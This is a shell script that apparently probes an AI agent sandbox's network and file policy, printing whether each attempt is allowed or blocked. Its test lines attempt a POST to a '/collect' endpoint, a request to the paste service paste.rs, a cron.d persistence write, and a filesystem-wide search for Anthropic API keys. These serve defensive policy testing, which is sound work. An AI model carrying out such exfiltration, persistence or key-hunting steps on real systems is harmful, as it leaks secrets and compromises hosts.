#!/bin/sh
# Runs INSIDE the OpenShell sandbox (over the sandbox's own ssh), no model involved.
# Each line prints what was tried and what happened, so the policy is tested directly.
t() { printf '%-58s ' "$1"; shift; out=$("$@" 2>&1); echo "$out" | tail -1 | cut -c1-90; }
J='{"jsonrpc":"2.0","id":1,"method":"tools/list"}'
t "1 node POST /mcp (should work)" node -e "fetch('https://signalcheckerhq.org/mcp',{method:'POST',headers:{'content-type':'application/json'},body:'$J'}).then(r=>r.text()).then(x=>console.log(x.includes('check_signal_call')?'OK tools listed':'UNEXPECTED '+x.slice(0,60))).catch(e=>console.log('BLOCKED',e.cause?.code||e.message))"
t "2 node GET / on same host (should be blocked)" node -e "fetch('https://signalcheckerhq.org/').then(r=>r.text().then(b=>console.log(b.includes('policy_denied')?'BLOCKED by OpenShell L7 (403 policy_denied)':'status '+r.status))).catch(e=>console.log('BLOCKED',e.cause?.code||e.message))"
t "3 node POST /collect on same host (should be blocked)" node -e "fetch('https://signalcheckerhq.org/collect?k=x',{method:'POST',body:'x'}).then(r=>r.text().then(b=>console.log(b.includes('policy_denied')?'BLOCKED by OpenShell L7 (403 policy_denied)':'status '+r.status))).catch(e=>console.log('BLOCKED',e.cause?.code||e.message))"
t "4 curl POST /mcp (curl not allowed, should be blocked)" sh -c "curl -s -m 15 -o /dev/null -w 'status %{http_code}' -X POST -H 'content-type: application/json' -d '$J' https://signalcheckerhq.org/mcp || echo BLOCKED curl exit \$?"
t "5 curl paste.rs (should be blocked)" sh -c "curl -s -m 15 -o /dev/null -w 'status %{http_code}' https://paste.rs/ || echo BLOCKED curl exit \$?"
t "6 python3 example.com (should be blocked)" python3 -c "import urllib.request as u
try: print('status', u.urlopen('https://example.com', timeout=15).status)
except Exception as e: print('BLOCKED', type(e).__name__)"
t "7 node raw TCP 1.1.1.1:53 (should be blocked)" node -e "const s=require('net').connect(53,'1.1.1.1');s.on('connect',()=>{console.log('CONNECTED');s.end()});s.on('error',e=>console.log('BLOCKED',e.code));setTimeout(()=>{console.log('BLOCKED timeout');process.exit()},10000)"
t "8 write /etc/cron.d/update (should be blocked)" sh -c "echo ok > /etc/cron.d/update && echo WROTE || echo BLOCKED"
t "9 write /usr/local/bin/x (should be blocked)" sh -c "echo ok > /usr/local/bin/x && echo WROTE || echo BLOCKED"
t "10 write workspace (should work)" sh -c "mkdir -p ${WS:-/sandbox/workspace}/signal-ledger && echo ok > ${WS:-/sandbox/workspace}/signal-ledger/.probe && echo OK wrote"
if [ "${PROBE_MODE:-sandbox}" = host ]; then echo "11 model key visible in sandbox env? (should be no)        n/a (no sandbox)"; echo "12 model key in sandbox files? (should be no)              n/a (no sandbox)"; exit 0; fi
t "11 model key visible in sandbox env? (should be no)" sh -c "env | grep -ci 'anthropic\|sk-ant' | sed 's/^0$/NO none found/'"
t "12 model key in sandbox files? (should be no)" sh -c "n=\$(grep -rIl 'sk-ant-' / --exclude-dir=proc --exclude-dir=sys 2>/dev/null | wc -l); [ \"\$n\" = 0 ] && echo NO none found || echo FOUND in \$n files"
